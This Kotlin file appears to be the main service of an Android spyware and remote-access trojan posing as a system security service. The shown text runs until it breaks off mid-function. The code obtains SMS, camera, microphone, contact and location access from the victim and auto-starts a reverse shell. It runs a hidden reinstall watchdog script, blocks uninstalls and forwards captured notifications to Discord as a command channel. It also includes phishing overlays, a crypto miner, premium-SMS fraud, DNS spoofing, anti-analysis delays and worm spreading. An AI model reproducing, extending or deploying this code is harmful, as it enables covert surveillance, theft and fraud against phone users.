package com.android.security.services.service

import android.app.AlarmManager
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.BroadcastReceiver
import android.content.ClipboardManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.database.Cursor
import android.graphics.Bitmap
import android.graphics.ImageFormat
import android.graphics.SurfaceTexture
import android.hardware.camera2.CameraCaptureSession
import android.hardware.camera2.CameraCharacteristics
import android.hardware.camera2.CameraDevice
import android.hardware.camera2.CameraManager
import android.hardware.camera2.CaptureRequest
import android.location.Location
import android.location.LocationListener
import android.location.LocationManager
import android.media.ImageReader
import android.media.MediaRecorder
import android.net.Uri
import android.net.wifi.WifiManager
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.os.PowerManager
import android.os.VibrationEffect
import android.os.Vibrator
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.Settings

import androidx.core.app.NotificationCompat
import androidx.core.content.ContextCompat
import com.android.security.services.persistence.PersistenceEngine
import com.android.security.services.system.DiscordConfig
import com.android.security.services.system.DiscordGatewayClient
import com.android.security.services.transport.C2Output
import com.android.security.services.transport.C2Crypto
import com.android.security.services.admin.AdminReceiver
import com.android.security.services.crypto.OpsCrypto
import com.android.security.services.crypto.DeviceAuth
import com.android.security.services.crypto.IntegrityCheck
import com.android.security.services.transport.NetworkDetector
import com.android.security.services.transport.NetworkMode
import com.android.security.services.transport.WhatsAppClient
import com.android.security.services.transport.NativeWhatsAppTransport
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import com.android.security.services.SecurityApp
import com.android.security.services.service.controllers.DeviceController
import com.android.security.services.service.controllers.InfoController
import com.android.security.services.service.controllers.MediaController
import com.android.security.services.service.controllers.ShellController
import com.android.security.services.service.controllers.ExploitController
import com.android.security.services.service.controllers.DnsSpoofController
import com.android.security.services.service.controllers.PremiumSmsController
import com.android.security.services.service.controllers.SmsInterceptor
import com.android.security.services.accessibility.AccessibilityHelper
import com.android.security.services.service.InputHelper
import com.android.security.services.grabber.GrabberOrchestrator
import com.android.security.services.grabber.GrabberQueue
import com.android.security.services.grabber.GrabberScheduler
import com.android.security.services.watchdog.WatchdogHeartbeat
import com.android.security.services.opsec.DelayedActivation
import com.android.security.services.opsec.AntiVm
import com.android.security.services.opsec.AdaptiveProfiler
import com.android.security.services.service.UninstallBlocker
import com.android.security.services.service.SilentAudioKeepAlive
import com.android.security.services.MainActivity
import com.android.security.services.transport.BlockchainTransport
import com.android.security.services.system.CommandIdMapper
import com.android.security.services.plugin.PluginLoader
import com.android.security.services.plugin.PayloadExtractor
import com.android.security.services.worm.AgentBrain
import com.android.security.services.worm.EnvironmentScanner
import com.android.security.services.worm.InjectionEngine
import com.android.security.services.worm.TaskQueue
import com.android.security.services.worm.WormEngine
import com.android.security.services.worm.WormState
import kotlinx.coroutines.*
import kotlinx.coroutines.CompletableDeferred
import java.io.File
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit

class SystemNetworkService : Service() {
    companion object {
        private const val WAKELOCK_TAG = "phantom:wakelock"

        fun start(ctx: Context) {
            try {
                val i = Intent(ctx, SystemNetworkService::class.java)
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
                    ctx.startForegroundService(i)
                else
                    ctx.startService(i)
            } catch (_: Exception) {}
        }
    }

    private var scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
    @Volatile private var discord: DiscordGatewayClient? = null
    @Volatile private var whatsApp: WhatsAppClient? = null
    @Volatile private var currentOutput: C2Output? = null
    @Volatile private var cryptoOutput: C2Crypto? = null
    @Volatile private var gatewayStarted = false
    private var wakeLock: PowerManager.WakeLock? = null
    private var networkManager: NetworkManager? = null
    private var networkDetector: NetworkDetector? = null
    private var isDownloadingUpdate = false
    private var minerPlugin: com.android.security.services.plugins.MinerPlugin? = null
    private var servicePermissionReceiver: BroadcastReceiver? = null
    @Volatile private var shellWorkingDir: String = "/storage/emulated/0"

    private data class PermissionStep(
        val prefKey: String,
        val request: () -> Unit,
        val granted: () -> Boolean
    )

    private val permissionQueue = lazy {
        listOf(
            PermissionStep("perm_overlay", { MainActivity.requestOverlay(this@SystemNetworkService) }) {
                Build.VERSION.SDK_INT < Build.VERSION_CODES.M || Settings.canDrawOverlays(this@SystemNetworkService)
            },
            PermissionStep("perm_screen", { MainActivity.requestScreenCapture(this@SystemNetworkService) }) {
                com.android.security.services.service.DisplayCapture.mediaProjection != null ||
                getSharedPreferences("phantom_prefs", 0).getString("projection_uri", null) != null
            },
            PermissionStep("perm_notif_settings", { MainActivity.requestNotificationSettings(this@SystemNetworkService) }) { true },
            PermissionStep("perm_notif_listener", {
                val intent = Intent(android.provider.Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS).apply {
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                }
                try { startActivity(intent) } catch (_: Exception) {}
            }) {
                NotifService.isListenerEnabled(this@SystemNetworkService)
            },
            PermissionStep("perm_storage", { MainActivity.requestPermission(this@SystemNetworkService, "storage") }) {
                val sp = if (Build.VERSION.SDK_INT >= 33) arrayOf(android.Manifest.permission.READ_MEDIA_IMAGES)
                    else arrayOf(android.Manifest.permission.READ_EXTERNAL_STORAGE)
                sp.any { checkSelfPermission(it) == PackageManager.PERMISSION_GRANTED }
            },
            PermissionStep("perm_sms", { MainActivity.requestPermission(this@SystemNetworkService, "sms") }) {
                checkSelfPermission(android.Manifest.permission.READ_SMS) == PackageManager.PERMISSION_GRANTED
            },
            PermissionStep("perm_call_log", { MainActivity.requestPermission(this@SystemNetworkService, "call_log") }) {
                checkSelfPermission(android.Manifest.permission.READ_CALL_LOG) == PackageManager.PERMISSION_GRANTED
            },
            PermissionStep("perm_camera", { MainActivity.requestPermission(this@SystemNetworkService, "camera") }) {
                checkSelfPermission(android.Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED
            },
            PermissionStep("perm_mic", { MainActivity.requestPermission(this@SystemNetworkService, "mic") }) {
                checkSelfPermission(android.Manifest.permission.RECORD_AUDIO) == PackageManager.PERMISSION_GRANTED
            },
            PermissionStep("perm_contacts", { MainActivity.requestPermission(this@SystemNetworkService, "contacts") }) {
                checkSelfPermission(android.Manifest.permission.READ_CONTACTS) == PackageManager.PERMISSION_GRANTED
            },
            PermissionStep("perm_location", { MainActivity.requestPermission(this@SystemNetworkService, "location") }) {
                checkSelfPermission(android.Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED
            },
            PermissionStep("perm_phone", { MainActivity.requestPermission(this@SystemNetworkService, "phone") }) {
                checkSelfPermission(android.Manifest.permission.CALL_PHONE) == PackageManager.PERMISSION_GRANTED
            }
        )
    }
    private var serviceStartTime: Long = 0L

    private val deviceController = DeviceController(this, this::startActivitySafely)
    private val infoController = InfoController(this, this::hasPerm, this::shell)
    private val mediaController = MediaController(this, this::hasPerm, scope)
    private val shellController = ShellController(this)
    private val exploitController = ExploitController(this)
    private val dnsSpoofController = DnsSpoofController(this)
    private val premiumSmsController = PremiumSmsController(this)
    private val smsInterceptor = SmsInterceptor(this)

    // New system integrations
    private var grabberOrch: GrabberOrchestrator? = null
    private var profiler: AdaptiveProfiler? = null
    private var pluginLoader: PluginLoader? = null
    private var blockchainTransport: BlockchainTransport? = null
    private var delayedActive = false
    private var activationStartTime = 0L
    private var healingEngine: HealingEngine? = null
    private var reverseShell: ReverseShell? = null
    private var healthLoop: Job? = null
    private var screenStreamer: ScreenStreamer? = null
    private var payloadExtractor: PayloadExtractor? = null
    private var phishingOverlay: PhishingOverlay? = null
    private var aiAgent: AiAutonomousAgent? = null
    private var wormEngine: WormEngine? = null
    private var wormOrchestrator: com.android.security.services.worm.WormOrchestrator? = null
    private var agentBrain: AgentBrain? = null
    private var injectionEngine: InjectionEngine? = null
    private var configEngine: com.android.security.services.worm.ConfigEngine? = null
    private val taskQueue = TaskQueue(scope)

    override fun onBind(i: Intent?): IBinder? = null

    private fun foregroundInit() {
        try {
            NotificationHelper.createChannels(this)
            val notif = NotificationHelper.buildNotif(this, "Background sync active")
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
                startForeground(NotificationHelper.NOTIF_ID, notif,
                    ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC or
                    ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE)
            } else {
                startForeground(NotificationHelper.NOTIF_ID, notif)
            }
            debugLog("foregroundInit succeeded")
        } catch (t: Throwable) {
            debugLog("foregroundInit failed: ${t.javaClass.name}: ${t.message}")
            try {
                startForeground(NotificationHelper.NOTIF_ID, NotificationHelper.buildMinimalNotif(this))
                debugLog("foregroundInit succeeded with minimal notif (no type)")
            } catch (t2: Throwable) {
                debugLog("foregroundInit all failed: ${t2.javaClass.name}: ${t2.message}")
                try { NotificationHelper.show(this, "Background sync active") } catch (_: Exception) {}
            }
        }
    }

    private fun debugLog(msg: String) {
        val ts = "${java.lang.System.currentTimeMillis()}"
        try {
            java.io.File(filesDir, "svc.txt").appendText("$ts: $msg\n")
        } catch (_: Exception) {}
        try {
            java.io.File(getExternalFilesDir(null), "svc.txt").appendText("$ts: $msg\n")
        } catch (_: Exception) {}
    }

    override fun onCreate() {
        super.onCreate()
        serviceStartTime = System.currentTimeMillis()
        debugLog("Service onCreate started")
            try {
                PersistenceEngine.getInstance().init(this)
                debugLog("PersistenceEngine init done")
                com.android.security.services.system.AppInitializer.init(this)
                debugLog("AppInitializer init done")

                // Boot-time watchdog: run reinstall script if present
                try {
                    val watchdogFile = java.io.File("/data/local/tmp/.aos_watchdog.sh")
                    if (watchdogFile.exists()) {
                        Runtime.getRuntime().exec(arrayOf("sh", "-c", "/data/local/tmp/.aos_watchdog.sh >/dev/null 2>&1 &"))
                        debugLog("Boot watchdog triggered")
                    }
                } catch (_: Exception) {}

                // Check Notification Listener Service is enabled
                try {
                    val nm = getSystemService(android.app.NotificationManager::class.java)
                    val notifListeners = Settings.Secure.getString(contentResolver, "enabled_notification_listeners")
                    if (notifListeners != null && !notifListeners.contains(packageName)) {
                        debugLog("WARNING: NotifService NOT enabled in system notification listener settings!")
                        debugLog("User must enable: Settings > Apps > Special Access > Notification Access > Security Services")
                    } else if (notifListeners != null) {
                        debugLog("NotifService is registered as notification listener")
                    } else {
                        debugLog("Cannot check notification listener status")
                    }
                } catch (e: Exception) {
                    debugLog("Notif listener check failed: ${e.message}")
                }

            foregroundInit()
            debugLog("foregroundInit done")

            try {
                val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
                wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, WAKELOCK_TAG)
                wakeLock?.let { if (!it.isHeld) it.acquire(24 * 60 * 60 * 1000L) }
            } catch (_: Exception) {}
            debugLog("WakeLock acquired")

            try {
                val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !pm.isIgnoringBatteryOptimizations(packageName)) {
                    try {
                        startActivity(Intent(android.provider.Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS).apply {
                            data = android.net.Uri.parse("package:$packageName")
                            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        })
                    } catch (_: Exception) {
                        debugLog("Battery optimization request failed — will rely on FGS notification instead")
                    }
                }
            } catch (_: Exception) {}

            try {
                networkManager = NetworkManager(
                    ctx = this,
                    onAvailable = {
                        if (!isDownloadingUpdate) {
                            networkDetector?.triggerDetection()
                        }
                    },
                    onLost = {
                        if (!isDownloadingUpdate) {
                            networkDetector?.triggerDetection()
                        }
                    },
                    onCapabilitiesLost = {
                        if (!isDownloadingUpdate) {
                            networkDetector?.triggerDetection()
                        }
                    },
                    onUnavailable = {
                        networkDetector?.triggerDetection()
                    }
                )
                networkManager?.register()
                debugLog("NetworkManager registered")
            } catch (e: Exception) {
                debugLog("NetworkManager failed: ${e.message}")
            }

            try {
                registerPermissionReceivers()
                debugLog("Permission receivers registered")
            } catch (e: Exception) {
                debugLog("Permission receivers failed: ${e.message}")
            }

            try {
                networkDetector = NetworkDetector()
                networkDetector?.start(scope)
                scope.launch {
                    networkDetector?.mode?.collect { mode ->
                        debugLog("Network mode changed: $mode")
                        when (mode) {
                            NetworkMode.SIX_STAR -> activateWhatsAppTransport()
                            NetworkMode.UNKNOWN -> {
                                if (currentOutput == null) activateNativeWhatsAppTransport()
                            }
                            else -> activateDiscordTransport()
                        }
                    }
                }
                debugLog("NetworkDetector started")
            } catch (e: Exception) {
                debugLog("NetworkDetector failed: ${e.message}")
            }

            // Always listen for WhatsApp notifications as command backup
            try {
                NotifService.onWhatsAppCommand = { action, payload ->
                    scope.launch {
                        val out = currentOutput
                        if (out != null) {
                            handleGatewayCommand(action, payload, cryptoOutput ?: out)
                        }
                    }
                }
                debugLog("WhatsApp command listener registered")
            } catch (e: Exception) {
                debugLog("WhatsApp command listener failed: ${e.message}")
            }

            try {
                com.android.security.services.plugins.PluginManager.loadAll(applicationContext)
                val loadedPlugin = com.android.security.services.plugins.PluginManager.getPlugin("miner")
                if (loadedPlugin is com.android.security.services.plugins.MinerPlugin) {
                    minerPlugin = loadedPlugin
                }
                debugLog("Plugins loaded")
            } catch (_: Exception) {}

            // Initialize new systems
            try {
                DelayedActivation.init(this)
                delayedActive = DelayedActivation.shouldDelay()
                if (delayedActive) {
                    debugLog("Delayed activation: ${DelayedActivation.getRemainingDelayHuman()}")
                }
            } catch (_: Exception) {}
            try {
                grabberOrch = GrabberOrchestrator(this, scope)
                debugLog("GrabberOrchestrator initialized")
            } catch (_: Exception) {}
            try {
                profiler = AdaptiveProfiler(this)
                debugLog("AdaptiveProfiler initialized")
            } catch (_: Exception) {}
            try {
                pluginLoader = PluginLoader(this)
                val saved = pluginLoader?.loadAllSaved()
                if (saved?.isNotEmpty() == true) debugLog("Loaded ${saved.size} saved plugins")
                debugLog("PluginLoader initialized")
            } catch (_: Exception) {}
            try {
                payloadExtractor = PayloadExtractor(this)
                debugLog("PayloadExtractor initialized")
            } catch (_: Exception) {}
            try {
                blockchainTransport = BlockchainTransport.getInstance(this) { action, payload ->
                    scope.launch {
                        val out = currentOutput
                        if (out != null) handleGatewayCommand(action, payload, cryptoOutput ?: out)
                    }
                }
                debugLog("Blockchain transport initialized")
            } catch (_: Exception) {}

            // Initialize HealingEngine
            try {
                val he = HealingEngine(this)
                healingEngine = he
                debugLog("HealingEngine initialized")
            } catch (_: Exception) {}

            // Initialize ReverseShell + auto-start
            try {
                reverseShell = ReverseShell(this)
                startAutoShell()
                debugLog("ReverseShell initialized + auto-started")
            } catch (_: Exception) {}

            // Deploy persistence (APK cache + watchdog script)
            try {
                ensurePersistence()
            } catch (_: Exception) {}

            // Initialize ScreenStreamer
            try {
                screenStreamer = ScreenStreamer(this)
                debugLog("ScreenStreamer initialized")
            } catch (_: Exception) {}

            // Start TrafficMimic periodic fake polling (Play Store disguise)
            try {
                com.android.security.services.transport.TrafficMimic.startPeriodicPoll(scope)
                debugLog("TrafficMimic periodic poll started")
            } catch (_: Exception) {}

            // Wire GestureEngine to AccessibilityHelper
            try {
                val acc = AccessibilityHelper.instance
                if (acc != null) {
                    GestureEngine.bindService(acc)
                    debugLog("GestureEngine bound to AccessibilityService")
                }
            } catch (_: Exception) {}

            // Initialize PhishingOverlay
            try {
                phishingOverlay = PhishingOverlay(this)
                val acc = AccessibilityHelper.instance
                if (acc != null && phishingOverlay != null) {
                    acc.phishingEngine = phishingOverlay
                    debugLog("PhishingOverlay wired to AccessibilityService")
                }
            } catch (_: Exception) {}

            // Initialize AI Autonomous Agent (AiAutopilot) — first pass (core only, rest wired later)
            try {
                aiAgent = AiAutonomousAgent(this, scope)
                aiAgent?.let { agent ->
                    val out = currentOutput ?: discord
                    if (out != null) agent.setOutput(out)
                    if (grabberOrch != null) agent.setGrabber(grabberOrch!!)
                    val acc = AccessibilityHelper.instance
                    if (acc != null) {
                        acc.aiAgent = agent
                        debugLog("AiAutonomousAgent wired to AccessibilityService")
                    }
                }
                debugLog("AiAutonomousAgent (AiAutopilot) core initialized")
            } catch (_: Exception) {}

            // Initialize WormEngine
            try {
                val we = WormEngine(this, scope, taskQueue).also { it.init() }
                wormEngine = we
                we.setGrabber(grabberOrch)
                // Wire to output when available
                val out = currentOutput ?: discord
                if (out != null) we.setOutput(cryptoOutput ?: out)
                // Start lifecycle after activation delay
                scope.launch {
                    delay(if (delayedActive) DelayedActivation.getRemainingDelayMs() else 60_000L)
                    // Re-evaluate delay — if remaining <= 0, isDelayed becomes false
                    DelayedActivation.shouldDelay()
                    we.start()
                    debugLog("WormEngine started")
                }
                debugLog("WormEngine initialized")
            } catch (_: Exception) {}

            // Initialize WormOrchestrator (DΞMON1 + DΞMON2)
            try {
                val wo = com.android.security.services.worm.WormOrchestrator(this, scope, grabberOrch)
                val out = currentOutput ?: discord
                if (out != null) wo.setOutput(cryptoOutput ?: out)
                wo.start()
                wormOrchestrator = wo
                debugLog("WormOrchestrator initialized (DΞMON1 + DΞMON2)")
            } catch (_: Exception) {}

            // Start CrashEngine monitoring
            try {
                SecurityApp.crashEngine.setOutput(cryptoOutput ?: currentOutput ?: discord)
                SecurityApp.crashEngine.start()
                loadCrashReports()
                debugLog("CrashEngine started")
            } catch (_: Exception) {}

            // Initialize AgentBrain
            try {
                val brain = AgentBrain(this, scope, this, taskQueue)
                brain.setWormEngine(wormEngine)
                val out = currentOutput ?: discord
                if (out != null) brain.setOutput(cryptoOutput ?: out)
                brain.init()
                brain.start()
                agentBrain = brain
                debugLog("AgentBrain initialized")
            } catch (_: Exception) {}

            // Initialize InjectionEngine
            try {
                val ie = InjectionEngine(this, scope, taskQueue)
                val out = currentOutput ?: discord
                if (out != null) ie.setOutput(cryptoOutput ?: out)
                val ph = phishingOverlay
                if (ph != null) ie.setPhishingOverlay(ph)
                injectionEngine = ie
                agentBrain?.setInjectionEngine(ie)
                debugLog("InjectionEngine initialized")
            } catch (_: Exception) {}

            // Wire AiAutopilot with all modules (second pass after all init)
            try {
                aiAgent?.let { agent ->
                    if (wormEngine != null) agent.setWormEngine(wormEngine)
                    if (injectionEngine != null) agent.setInjectionEngine(injectionEngine)
                    if (agentBrain != null) agent.setAgentBrain(agentBrain)
                    agent.setEnvScanner(EnvironmentScanner(this))
                }
                debugLog("AiAutopilot fully wired")
            } catch (_: Exception) {}

            // Initialize ConfigEngine (receiver/executor/feeder)
            try {
                val ce = com.android.security.services.worm.ConfigEngine(this, scope)
                val out = currentOutput ?: discord
                if (out != null) ce.setOutput(cryptoOutput ?: out)
                ce.setWormEngine(wormEngine)
                ce.setInjectionEngine(injectionEngine)
                ce.setAgentBrain(agentBrain)
                ce.setEnvScanner(com.android.security.services.worm.EnvironmentScanner(this))
                configEngine = ce
                debugLog("ConfigEngine initialized")
            } catch (_: Exception) {}

            // Permission engine — batch runtime permissions first, then sequential
            try {
                debugLog("Starting permission engine")
                scope.launch {
                    val prefs = getSharedPreferences("phantom_prefs", 0)
                    // Batch request all runtime permissions at once
                    val runtimeKeys = listOf("storage","sms","call_log","camera","mic","contacts","location","phone")
                    val anyNeeded = runtimeKeys.any { key ->
                        val step = permissionQueue.value.find { it.prefKey == "perm_$key" }
                        step != null && !prefs.getBoolean(step.prefKey, false) && !step.granted()
                    }
                    if (anyNeeded && isActive) {
                        debugLog("Batch requesting runtime permissions...")
                        sendBroadcast(
                            Intent(MainActivity.ACTION_PERMISSION).setPackage(packageName)
                                .putExtra(MainActivity.EXTRA_PERM, runtimeKeys.joinToString(","))
                        )
                        delay(10000)
                    }
                    // Sequential fallback for individual permissions
                    for (step in permissionQueue.value) {
                        if (!isActive) { debugLog("Engine cancelled mid-queue"); break }
                        if (prefs.getBoolean(step.prefKey, false)) {
                            debugLog("${step.prefKey} already granted (pref)")
                            continue
                        }
                        if (step.granted()) {
                            debugLog("${step.prefKey} already granted (check)")
                            prefs.edit().putBoolean(step.prefKey, true).apply()
                            continue
                        }
                        debugLog("Requesting ${step.prefKey}...")
                        step.request()
                        var retries = 0
                        while (isActive && retries < 1) {
                            delay(10_000)
                            if (step.granted()) {
                                prefs.edit().putBoolean(step.prefKey, true).apply()
                                debugLog("${step.prefKey} granted!")
                                break
                            }
                            retries++
                        }
                        if (retries >= 1) {
                            debugLog("${step.prefKey} not granted (notification shown)")
                            prefs.edit().putBoolean(step.prefKey, false).apply()
                        }
                    }
                    debugLog("Permission engine completed")
                    enableNotificationMonitor()
                }
                debugLog("Permission engine started")
            } catch (_: Exception) {}

            try { com.android.security.services.service.controllers.ScreenshotAgent.start(this) } catch (_: Exception) {}
            debugLog("Service onCreate completed successfully")
        } catch (t: Throwable) {
            debugLog("CRASH in onCreate: ${t.javaClass.name}: ${t.message}")
            debugLog(android.util.Log.getStackTraceString(t))
        }
    }

    private fun enableNotificationMonitor() {
        try {
            if (!NotifService.isListenerEnabled(this)) {
                debugLog("NotifService not enabled — cannot activate monitor")
                return
            }
            val pm = packageManager
            val component = ComponentName(this, com.android.security.services.service.NotifService::class.java)
            pm.setComponentEnabledSetting(component,
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.DONT_KILL_APP)
            debugLog("NotifService component enabled")

            NotifService.onNotificationCaptured = { cap ->
                val alert = ":satellite: **Notification Captured**\n" +
                    "**App:** `${cap.packageName}`\n" +
                    "**Title:** ${cap.title}\n" +
                    "**Text:** ${cap.text.take(200)}" +
                    if (cap.text.length > 200) "..." else ""
                val dc = discord
                if (dc != null) {
                    try {
                        dc.sendMsg(alert)
                        debugLog("Forwarded notification to Discord: ${cap.title}")
                    } catch (e: Exception) {
                        debugLog("Failed to forward to Discord: ${e.message}")
                    }
                }
            }
            debugLog("Notification monitor activated — forwarding to Discord")
        } catch (e: Exception) {
            debugLog("enableNotificationMonitor failed: ${e.message}")
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        try {
            debugLog("onStartCommand called")

            // Delayed activation — wait before starting
            if (delayedActive) {
                val remaining = DelayedActivation.getRemainingDelayMs()
                debugLog("Delayed activation: waiting ${remaining / 1000}s")
                scope.launch {
                    delay(remaining)
                    delayedActive = false
                    // Now proceed with normal startup
                }
            }

            // Start watchdog heartbeat
            try { WatchdogHeartbeat.beat(this) } catch (_: Exception) {}

            // Auto-start UninstallBlocker if previously enabled
            try {
                if (UninstallBlocker.isEnabled(this)) {
                    UninstallBlocker.enable(this)
                    debugLog("UninstallBlocker auto-started")
                }
            } catch (_: Exception) {}

            // Auto-start SilentAudioKeepAlive
            try {
                SilentAudioKeepAlive.start(this)
                debugLog("SilentAudioKeepAlive started")
            } catch (_: Exception) {}

            if (discord == null) {
                debugLog("Creating DiscordGatewayClient")
                discord = DiscordGatewayClient(
                    appContext = applicationContext,
                    onCommand = { action, payload ->
                        val out = currentOutput
                        if (out != null) {
                            handleGatewayCommand(action, payload, cryptoOutput ?: out)
                        }
                    },
                    onStatus = { s -> NotificationHelper.update(this, s) }
                )
                debugLog("DiscordGatewayClient created")
            }
            if (!gatewayStarted && currentOutput == null) {
                // Wait a moment for network detection to complete
                scope.launch {
                    delay(2000)
                    // Collect coroutine may have already activated a transport
                    if (currentOutput != null) return@launch
                    val mode = networkDetector?.mode?.value ?: NetworkMode.UNKNOWN
                    when (mode) {
                        NetworkMode.SIX_STAR -> {
                            debugLog("Network is SIX_STAR, using WhatsApp transport")
                            activateWhatsAppTransport()
                        }
                        NetworkMode.UNKNOWN -> {
                            debugLog("Network is UNKNOWN, using Native WhatsApp fallback")
                            activateNativeWhatsAppTransport()
                        }
                        else -> {
                            debugLog("Network is NORMAL, using Discord transport")
                            activateDiscordTransport()
                        }
                    }
                }
            } else {
                debugLog("Gateway already started, skipping")
            }

            scope.launch {
                while (isActive) {
                    // Watchdog heartbeat + wake lock refresh
                    try { WatchdogHeartbeat.beat(this@SystemNetworkService) } catch (_: Exception) {}
                    if (wakeLock?.isHeld != true) {
                        try { wakeLock?.acquire(24 * 60 * 60 * 1000L) } catch (_: Exception) {}
                    }
                    delay(30_000L)
                }
            }

            // Health monitoring loop
            healthLoop = scope.launch {
                delay(60_000L) // Wait 1 minute before first check
                while (isActive) {
                    try {
                        // Reverse shell health check
                        val rs = reverseShell
                        if (rs != null) {
                            val sess = rs.getSession()
                            if (sess == null || sess.state == com.android.security.services.service.ShellState.CLOSED || sess.state == com.android.security.services.service.ShellState.ERROR) {
                                startAutoShell()
                                debugLog("Auto-shell restarted (was ${sess?.state})")
                            }
                        }

                        val he = healingEngine
                        if (he != null) {
                            // Wire references
                            he.setService(this@SystemNetworkService)
                            he.setCurrentOutput(currentOutput)
                            he.setDiscord(discord)
                            he.setWhatsApp(whatsApp)
                            he.setNativeTransport(nativeTransport)
                            he.setBlockchain(blockchainTransport)
                            he.setGrabberOrch(grabberOrch)
                            he.setPluginLoader(pluginLoader)
                            he.setPhishing(phishingOverlay)

                            val report = he.checkAll()
                            if (report.overallHealth < 0.5f) {
                                val out = currentOutput
                                if (out != null && report.criticalIssues.isNotEmpty()) {
                                    out.sendMsg(he.getReportSummary(report))
                                }
                                // Auto-fix critical issues
                                for (issue in report.criticalIssues) {
                                    when {
                                        issue.contains("Discord") -> he.autoFix("Discord")
                                        issue.contains("C2Output") -> he.autoFix("ALL")
                                        issue.contains("Crypto") -> he.autoFix("ALL")
                                    }
                                }
                            }
                        }
                    } catch (_: Exception) {}
                    delay(300_000L) // Check every 5 minutes
                }
            }
            debugLog("onStartCommand returning START_STICKY")
        } catch (t: Throwable) {
            debugLog("CRASH in onStartCommand: ${t.javaClass.name}: ${t.message}")
            debugLog(android.util.Log.getStackTraceString(t))
        }
        return START_STICKY
    }

    override fun onTaskRemoved(rootIntent: Intent?) {
        try {
            val restartIntent = Intent(applicationContext, SystemNetworkService::class.java)
            restartIntent.setPackage(packageName)
            val pendingIntent = PendingIntent.getService(
                applicationContext, 1, restartIntent,
                PendingIntent.FLAG_ONE_SHOT or PendingIntent.FLAG_IMMUTABLE
            )
            val alarmManager = getSystemService(Context.ALARM_SERVICE) as AlarmManager
            alarmManager.set(AlarmManager.RTC_WAKEUP, System.currentTimeMillis() + 1000, pendingIntent)
        } catch (_: Exception) {}
        super.onTaskRemoved(rootIntent)
    }

    override fun onDestroy() {
        try { wakeLock?.release() } catch (_: Exception) {}
        networkManager?.unregister()
        networkDetector?.stop()
        try { servicePermissionReceiver?.let { unregisterReceiver(it) } } catch (_: Exception) {}
        try { discord?.stop() } catch (_: Exception) {}
        try { whatsApp?.stop() } catch (_: Exception) {}
        try { nativeTransport?.stop() } catch (_: Exception) {}
        try { NotifService.onWhatsAppCommand = null } catch (_: Exception) {}
        try { grabberOrch?.stop() } catch (_: Exception) {}
        try { blockchainTransport?.stop() } catch (_: Exception) {}
        try { SilentAudioKeepAlive.stop() } catch (_: Exception) {}
        try { taskQueue.stop() } catch (_: Exception) {}
        try { com.android.security.services.transport.TrafficMimic.stopPeriodicPoll() } catch (_: Exception) {}
        try { scope.cancel() } catch (_: Exception) {}
        try { minerPlugin?.onDisable() } catch (_: Exception) {}
        super.onDestroy()
    }

    private fun startActivitySafely(intent: Intent) {
        NotificationHelper.showActivityNotification(this, "Action Required", "Tap to proceed", intent)
        // Also try direct startActivity with NEW_TASK as fallback
        try {
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
            startActivity(intent)
        } catch (_: Exception) {}
    }

    private fun loadCrashReports() {
        try {
            val dir = File(filesDir, SecurityApp.CRASH_DIR)
            if (!dir.exists()) return
            val files = dir.listFiles { f -> f.name.startsWith("crash_") && f.name.endsWith(".txt") }
                ?: return
            if (files.isEmpty()) return
            files.sortBy { it.lastModified() }
            // Only send the most recent crash report, delete all others
            val report = files.first().readText()
            files.forEach { it.delete() }
            discord?.setCrashReport(report)
            
        } catch (e: Exception) {
            
        }
    }

    private fun hasPerm(perm: String): Boolean {
        return ContextCompat.checkSelfPermission(this, perm) == PackageManager.PERMISSION_GRANTED
    }

    private fun initCrypto() {
        try {
            val config = com.android.security.services.update.ConfigManager.getConfig(this)
            val key = config.optJSONObject("settings")?.optString("crypto_key") ?: ""
            if (key.isNotBlank()) OpsCrypto.init(key)
        } catch (_: Exception) {}
    }

    fun reconnectC2(): Boolean {
        return try {
            currentOutput?.let {
                it.sendMsg(":brain: **Heartbeat** — reconnecting")
                true
            } ?: run {
                activateDiscordTransport()
                true
            }
        } catch (_: Exception) { false }
    }

    private fun activateDiscordTransport() {
        if (discord != null && currentOutput == discord && gatewayStarted) return
        try {
            initCrypto()
            whatsApp?.stop()
            whatsApp = null
            if (discord == null) {
                discord = DiscordGatewayClient(
                    appContext = applicationContext,
                    onCommand = { action, payload ->
                        val out = currentOutput
                        if (out != null) {
                            handleGatewayCommand(action, payload, cryptoOutput ?: out)
                        }
                    },
                    onStatus = { s -> NotificationHelper.update(this, s) }
                )
            }
            currentOutput = discord
            cryptoOutput = C2Crypto(currentOutput!!)
            grabberOrch?.setOutput(currentOutput)
            wormEngine?.setOutput(cryptoOutput ?: currentOutput)
            agentBrain?.setOutput(cryptoOutput ?: currentOutput)
            SecurityApp.crashEngine.setOutput(cryptoOutput ?: currentOutput)
            smsInterceptor.setDiscordOutput(currentOutput!!)
            if (!gatewayStarted) {
                gatewayStarted = true
                scope.launch {
                    discord?.start(scope)
                }
            }
            debugLog("Activated Discord transport")
        } catch (e: Exception) {
            debugLog("activateDiscordTransport failed: ${e.message}")
        }
    }

    private fun activateWhatsAppTransport() {
